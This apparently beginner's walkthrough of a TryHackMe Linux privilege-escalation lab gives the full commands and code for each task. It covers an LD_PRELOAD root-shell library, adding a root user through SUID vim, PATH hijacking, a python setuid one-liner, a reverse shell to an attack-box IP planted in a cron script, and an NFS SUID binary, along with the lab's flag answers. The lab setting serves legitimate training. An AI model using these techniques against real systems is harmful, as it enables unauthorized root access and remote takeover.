# TryHackMe- Linux Privilege Escalation: Basics Walkthrough
I struggled on this room a few days ago — the instructions provided were sort of brief. I decided to bring to you this writeup from a complete beginner’s point of view — hopefully it will help you understand the room instructions and the room better and finish the tasks.

## Task 1 Introduction

An overview of the prerequisites and learning objectives of this room as always:

_Ready to escalate privileges!_

**No answer needed**

## Task 2 Privilege escalation: Sudo

Start the lab machine for task 2. I will not go over the material provided, since we will use it in the following questions anyways.

Straight to the question then:

_What is the full path of the program that john can run with sudo?_

We can check current situation related to root privileges using:

```
sudo -l
```

Run the command above in the lab machine.

Output:

<img width="1400" height="410" alt="image" src="https://github.com/user-attachments/assets/ef18bfa7-6f6c-4f80-9dac-4b89ac4e2785" />

Answer: /usr/bin/nano

---

_What are the contents of /root/flag.txt?_

To see the contents of /root/flag.txt, we need to attempt privilege escalation.

From the screenshot just now:

<img width="1400" height="410" alt="image" src="https://github.com/user-attachments/assets/7580f095-786c-4355-96a5-b06a3afec142" />

We see the `LD_PRELOAD` environment option.

`LD_PRELOAD` is a function that allows any program to use shared libraries.

We can see that the “env_keep” option is enabled. This means we can generate a shared library that will be loaded and executed before the program is run.

_“Please note that the LD_PRELOAD option will be ignored if the real user ID is different from the effective user ID.”_
_“The steps of this privilege escalation vector can be summarized as follows:
Check for LD_PRELOAD (with the env_keep option)
Write a simple C code compiled as a shared object (.so extension) file
Run the program with sudo rights and the LD_PRELOAD option pointing to our .so file”_

We did the first step already: `LD_PRELOAD` is present with the env_keep option.

So it’s time for the C code:

```
nano shell.c
```

Inside the text editor I manually typed out the C code example in the room (pasting didn’t work for me):

```
#include <unistd.h>
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h> 
void _init() {
unsetenv("LD_PRELOAD");
setgid(0);
setuid(0); system("/bin/bash");
}
```

* Notice I added another declaration at the top of the code: it is essential for both the setgid and setuid to work. **Without it you will get an error about implicit declaration of the setgid and setuid functions in the next step** — calling a function without a prior declaration is no longer allowed.
  
* According to the Linux manual pages, the declarations of `setgid()` and `setuid()` are both located in the `<unistd.h>` header file. Therefore adding a declaration of this function at the top of the provided code solves the problem.

<img width="1400" height="373" alt="image" src="https://github.com/user-attachments/assets/fd050deb-ba51-41bb-b55d-42614bd6b3a4" />

Now, we will compile `shell.c` using `gcc` into a shared object file:

```
gcc -fPIC -shared -o shell.so shell.c -nostartfiles
```

This should return no output:

<img width="1398" height="114" alt="image" src="https://github.com/user-attachments/assets/ba657e7a-d103-43f0-a6ee-125be04854f3" />

We can now use this shared object file when launching any program that john can run with sudo. For the next step, I used the commands

```
id
```

(making sure I’m john for proof of privilege escalation)

```
pwd
```
(to see my directory, aka the directory the code is in)

```
ls
```

(to make sure the files are in the directory)

After that, we use sudo and whatever executable we have (nano):

```
sudo LD_PRELOAD=/home/john/shell.so nano
```

* replace the directory after `LD_PRELOAD` to where your files are actually in
  
Upon running it we see a shell spawning with root privileges.

Running `id` and `whoami` confirms root access, and using

```
cat /root/flag.txt
```

returns the flag.

<img width="1326" height="502" alt="image" src="https://github.com/user-attachments/assets/6fdbb1e5-fba9-4a58-8356-88b00aca099f" />

Answer: **THM{SUDO-pwned-priv-esc}**

## Task 3 Privilege Escalation: SUID

_What is the full path of the binary in `/usr/bin/` that is vulnerable to a SUID exploitation?_

Run:

```
find / -type f -perm -04000 -ls 2>/dev/null
```

* lists files that have SUID or SGID bits set

Among the long result, we shall focus on the `/usr/bin` (binary) files:

<img width="1400" height="825" alt="image" src="https://github.com/user-attachments/assets/c7c33c10-1935-4bdd-a5bb-2e3387db3e63" />

There we see clearly:

**/usr/bin/vim.basic**

---

_What are the contents of the flag found in `/root/`?_

Again, we need privilege escalation. In the example, `nano` had a SUID bit set. In our case, we will use `vim.basic`.

Running:

```
vim.basic /etc/passwd
```

shows the following output:

<img width="1400" height="1394" alt="image" src="https://github.com/user-attachments/assets/3e4f65fb-4ea3-4459-9925-2d240243028c" />

Our goal is to add an user with root privileges:

* Press `G` to go to the last line of the file.

* Press `o` (lowercase letter o) to create a new line below and enter insert mode. _(This shows an error, ignore it. `vim.basic` warns that you lack permission, but SUID makes its effective user root, so the write succeeds anyway.)_

* Technically we are supposed to generate a hash ourselves, but I’ll just use the room’s example- add the line beneath:

```
hacker:$1$THM$WnbwlliCqxFRQepUTCkUT1:0:0:root:/root:/bin/bash
```

<img width="1400" height="290" alt="image" src="https://github.com/user-attachments/assets/d13563d6-9260-470f-8e15-f79098cfb98d" />

* Then press on the lab machine split view again, and press esc (click on it to tell the computer that by pressing esc you are telling vim.basic in the lab machine but not your computer). Pressing esc enters command mode in vim.basic.

* After that type:

```
:wq!
```

* And press enter to save and exit.
  
* You might encounter some errors:

<img width="1352" height="318" alt="image" src="https://github.com/user-attachments/assets/dc326a36-f79b-4d15-bb16-e75a0e37604d" />

But as long as you see “written”, you have successfully created an user.

Then, switch user:

```
su hacker
```

When we are prompted for a password:

```
password1
```

* You will not see any indication that you are typing just press enter when you are finished.
  
* `password1` is the hash from the example
* 
From the screenshot above we can see that we have successfully obtained a root shell.

* `id` and `whoami` to confirm root privileges
  
And

```
ls /root
```

to find the file name.

<img width="818" height="224" alt="image" src="https://github.com/user-attachments/assets/df9db103-3a94-43d0-8576-cc22b6a23928" />

Finally,

```
cat /root/root_priv_esc_flag.txt
```

<img width="1194" height="94" alt="image" src="https://github.com/user-attachments/assets/ad49da86-f53f-467e-9697-599bb7473460" />

And we got the flag!

Answer: **THM{root-by-SUID-vulns}**

## Task 4 Privilege Escalation: PATH

_Find a custom SUID binary on the target host, using the techniques you learned before. What is the full path of this binary?_

We run the command from Task 3:

```
find / -type f -perm -04000 -ls 2>/dev/null
```

And in the output:

<img width="1400" height="152" alt="image" src="https://github.com/user-attachments/assets/846bd452-1690-4b1d-a685-e8def201fc84" />

Answer: **/opt/path/mywhoami**

---

_Run the strings command on the SUID binary. What binary does it call from path?_

The SUID binary, from the last question is: `opt/path/mywhoami` .

We run the strings command on the SUID binary:

```
strings opt/path/mywhoami
```

Before I show you the output, let me tell you what we’re looking for:

* Most lines in the output are things like `GLIBC_2.2.5`, `libc.so.6`,` __libc_start_main` , etc.: those are library/symbol strings, ignore them.

* We are looking for short/bare command names, in this case:

<img width="1300" height="840" alt="image" src="https://github.com/user-attachments/assets/d2f96889-dbaa-44c6-a9af-62d2b68ddab8" />

Answer: **whoami**

---

_Exploit this behavior as you’ve seen in the example scenario, to hijack the PATH and gain root privileges. What are the contents of `/root/flag.txt`?_

Put simply, we are creating a fake `whoami` that spawns a root shell.

First we need to find writable directories:

```
find / -type d -writable 2> /dev/null | sort -u
```

* `sort -u` removes duplicate lines
  
I got the output:

<img width="1400" height="1292" alt="image" src="https://github.com/user-attachments/assets/d3c8debf-da2a-47ed-9498-961c8e4db887" />

In theory, we write to some other directories in the output, but /tmp is often the easiest because it’s world-writable by default on Linux.

We need to see it `/tmp` is present in path:

```
echo $PATH
```

<img width="1400" height="103" alt="image" src="https://github.com/user-attachments/assets/1d43bf21-57f6-4142-b420-47bd4b5e8fac" />

Just like the example in the room, it is not present. To add /tmp :

```
export PATH=/tmp:$PATH
```

Running echo $PATH again confirms that `/tmp` is first in `$PATH`.

<img width="1400" height="193" alt="image" src="https://github.com/user-attachments/assets/95925340-40eb-42b5-a5a4-0e5380cb545b" />

We will now create our fake whoami in the `/tmp` directory:

```
cd /tmp
```

To create a whoami binary or a script in this directory that will escalate our privileges:

```
echo "/bin/bash" > whoami
```

Giving it full permissions:

```
chmod 777 whoami
```
<img width="1370" height="162" alt="image" src="https://github.com/user-attachments/assets/d0499096-219d-4666-8355-c2401e46114b" />

Now we can run:

```
/opt/path/mywhoami
```

* Because this SUID binary has the SUID bit set, so its effective UID is root.

* The system tries to find `whoami` and the first one it finds is our fake `whoami`, and executes it has root.

* Our fake whoami runs /bin/bash, giving us a root shell.
  
Your prompt should change to something like this:

<img width="396" height="38" alt="image" src="https://github.com/user-attachments/assets/a4e240c5-3c94-4aef-9931-b887f0a50985" />

Upon running

```
id
```

We can confirm that we have obtained root privileges.

Now the flag:

```
cat /root/flag.txt
```

<img width="1092" height="284" alt="image" src="https://github.com/user-attachments/assets/91983296-f69b-4f9e-9eb2-d923fd9250d9" />

Answer: **THM{PATH-and-SUID-leadtoroot}**

## Task 5 Privilege Escalation: Capabilities

_How many binaries have set capabilities?_

We can use the getcap tool to list enabled capabilities:

```
getcap -r / 2>/dev/null
```

* -r/ stands for recursive, starting from root directory
  
* `2>/dev/null` redirects the standard errors (`2`) to `/dev/null` device (which discards all data written to it), keeping the output clean

<img width="1400" height="335" alt="image" src="https://github.com/user-attachments/assets/fa196abb-a765-4ecd-ab31-4df575dda365" />

We count simply count: 1, 2, 3, 4, 5, 6

Answer:**6**

---

_What is the full path of the binary that can be used to gain root through its capabilities?_

_“The cap_setuid+ep capability allows a binary to change its user ID to any user (including root) with the capability immediately active when executed.”_

From the output just now we can see `/usr/bin/python3.12` has the `cap_setuid+ep` capability, which therefore can be used to gain root.

Answer: **/usr/bin/python3.12**

---

_What are the contents of /root/flag.txt?_

* `/usr/bin/python3.12` has the `cap_setuid+ep` capability, this allows the interpreter to change its effective UID to root.
  
We execute a payload:

```
/usr/bin/python3.12 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

* You might notice I eliminated the :py3 : it is Vim’s internal command syntax, and running the command with python will trigger an error.
  
*`os.setuid(0)` : changes the process UID to root

* `os.system("/bin/bash")` : spawns a bash shell as root.
  
Upon running the command we see a shell spawned:

Run

```
whoami
```

to confirm root privileges.

For the flag:

```
cat /root/flag.txt
```

<img width="692" height="182" alt="image" src="https://github.com/user-attachments/assets/f22ddc02-26a0-4103-89a6-35a63defe69f" />


Answer: **THM{caps_getting_r00T}**

## Task 6 Privilege Escalation: Cron Jobs

_What is the full path of the cron job that can be exploited?_

I ran `cat /etc/crontab`, but no interesting results were returned. I moved on to listing the contents of `/etc/cron.d/`:

```
ls -la /etc/cron.d
```

The output returned a file called `cleanup`, a non-standard, custom configuration, unlike `e2scrub_all` and `sysstat`, which are expected.

<img width="1342" height="364" alt="image" src="https://github.com/user-attachments/assets/d51a9554-1288-4534-835a-6fde0740c771" />

Answer: **/etc/cron.d/cleanup**

---

_What are the contents of /root/flag.txt?_

From the output above, the permissions on this file are `-rw-r--r--` (owned by root), meaning we cannot modify the cron file itself. 

However, this file likely points to a script. We will attempt to read the contents of this cron file to see what script root is executing, and then check if that target script is writable by our current user (`john`).

Read the contents of cleanup:

```
cat /etc/cron.d/cleanup
```

<img width="1400" height="271" alt="image" src="https://github.com/user-attachments/assets/14145dcc-f6ea-48b5-b0ad-c5772bf15f48" />

We can see that root is executing the /usr/local/bin/cleanup.sh script- is it writable by John?

```
ls -l /usr/local/bin/cleanup.sh
```

<img width="1328" height="88" alt="image" src="https://github.com/user-attachments/assets/1df37a5a-8314-4ae5-b4c3-6dc1f6df8545" />

The script has the permissions `-rwx-rwx-rwx` — meaning the file is world writable!

We can modify it to create a reverse shell with root privileges:

```
nano /usr/local/bin/cleanup.sh
```

<img width="1400" height="1539" alt="image" src="https://github.com/user-attachments/assets/0f1dab2f-7b7d-4f9f-8d51-0b97eb963538" />

Delete the contents inside the file except for the #!/bin/bash line. We can safely ignore the “is not writable” warning.

Replace the contents with:

```
bash -i >& /dev/tcp/ATTACK_BOX_IP/6666 0>&1
```

Then press control X, Y and enter to save.

<img width="1400" height="1503" alt="image" src="https://github.com/user-attachments/assets/ad7c8c72-4ef9-421f-ab77-7c82855e98d6" />

We have successfully edited the file! Now go to your attack box, open terminal and execute:

```
nc -lvnp 6666
```

Wait until you recieve the incoming reverse shell connection with root privileges, and use

```
id
```

to confirm root.

Lastly,

```
cat /root/flag.txt
```

<img width="1400" height="485" alt="image" src="https://github.com/user-attachments/assets/37dd7dee-3665-4a87-a1a0-50c7f44b0bc8" />

And there we go!

Answer: **THM{g0t-r00t-from-cr0n}**

## Task 7 Privilege Escalation: NFS

_What is the full path of the mountable share?_

In the lab machine, run

```
cat /etc/exports
```

Output:

<img width="1386" height="132" alt="image" src="https://github.com/user-attachments/assets/86642f76-fe9b-4dee-a6d7-36d6e357a9f7" />

_“The critical element for this privilege escalation vector is the no_root_squash option you can see above. By default, NFS will change the root user to nfsnobody, stripping any file from operating with root privileges. If the no_root_squash option is present on a writable share, we can create an executable(that would be owned by root) with the SUID bit set and run it on the target system.”_

So we go to the attack box to enumerate the target shares:

```
showmount -e LAB_MACHINE_IP
```

Output:

<img width="1400" height="170" alt="image" src="https://github.com/user-attachments/assets/be79fd67-8d83-4ee0-a221-35807b967558" />

Answer: **/opt/nfs**

---

_What are the contents of /root/flag.txt?_

We can mount one of the `no_root_squash` shares to our attacking machine and start building our executable:

```
mkdir hi
```

```
mount -o rw 10.49.142.222:/opt/nfs /tmp/hi
```

Then:

```
cd /tmp/hi
```

And to make the simple executable:

```
nano nfs.c
```

Inside the file, paste the following code:

```
int main() {
setgid(0);
setuid(0);
system("/bin/bash");
return 0;
}
```

And control X, Y and enter to save.

To compile:

```
gcc nfs.c -o nfs -w -static
```

Then we set the SUID bit:

```
chmod +s nfs
```

* +s: Add the SUID (Set-User-ID) bit.
  
To confirm:

```
ls -l nfs
```

Your output should show something like this:

<img width="954" height="88" alt="image" src="https://github.com/user-attachments/assets/9615da7b-0592-4dac-9399-d21a7679e0c2" />

Go back to the lab machine:

```
cd /opt/nfs
```

And

```
ls -l
```

Your output should look like:

<img width="1040" height="192" alt="image" src="https://github.com/user-attachments/assets/b9efa709-8ce9-42ff-95fb-bb769a285bd6" />

Then we execute:

```
./nfs
```

You will see your terminal prompt change, run id or whoami to confirm root privileges, and

```
cat /root/flag.txt
```

<img width="1158" height="290" alt="image" src="https://github.com/user-attachments/assets/c08e6eed-15c8-40aa-a70d-65932c0052c4" />

Answer: **THM{exports-r00T-nfs}**

## Task 8 Conclusion

_“In this room, you worked through the most common misconfigurations that turn an ordinary Linux user into root.”_

_Done with the basics!_

**No answer needed**

---

This room took ages… yay finally done. Please leave a star if you think this was useful, and thank you for reading till the end. I look forward to seeing you in the next writeup! Bye.
